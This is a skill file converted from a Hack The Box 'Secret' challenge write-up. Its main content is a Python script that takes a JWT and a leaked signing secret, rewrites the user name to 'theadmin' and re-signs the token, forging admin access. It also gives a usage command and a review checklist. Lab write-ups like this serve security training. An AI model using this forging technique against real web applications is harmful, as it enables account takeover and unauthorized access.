---
id: challenge-secret-8767d0
name: Secret
description: Simple script for generating new JWT token for admin user. Usage:
category: web
triggers: [secret, jwt, unknown]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: nonickid-learnstuff-a1cf272302a8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Secret

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `nonickid-learnstuff-a1cf272302a8.json` (`TECH-ACE2CA22AE54094F`)
**Source validation:** `imported`

## When to use

- Secret
- jwt
- Unknown

## Steps

### 1. Hack The Box - Secret

Simple script for generating new JWT token for admin user. Usage:

```bash
python3 jwt_token.py --token  --secret
```

### 2. Hack The Box - Secret (command 2)

Simple script for generating new JWT token for admin user. Usage:

```python
import base64
import hmac
import hashlib
import argparse
import json

parser = argparse.ArgumentParser()
parser.add_argument('--token', metavar='', required=True, type=str)
parser.add_argument('--secret', metavar='', required=True, type=str)

args = parser.parse_args()

jwt_token = args.token.split('.')

header = json.loads(base64.b64decode(jwt_token[0] + '==').decode())
payload = json.loads(base64.b64decode(jwt_token[1] + '==').decode())

payload['name'] = 'theadmin'

header = json.dumps(header).encode('utf-8')
payload = json.dumps(payload).encode('utf-8')

header_payload = base64.b64encode(header).decode().strip('=') + '.' + base64.b64encode(payload).decode().strip('=')

signature = hmac.new(args.secret.encode('utf-8'), header_payload.encode('utf-8'), digestmod=hashlib.sha256).digest()
print('----------------')
print('New JWT Token')
print('----------------')
print(header_payload + '.' +  base64.b64encode(signature).decode().strip('='))
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
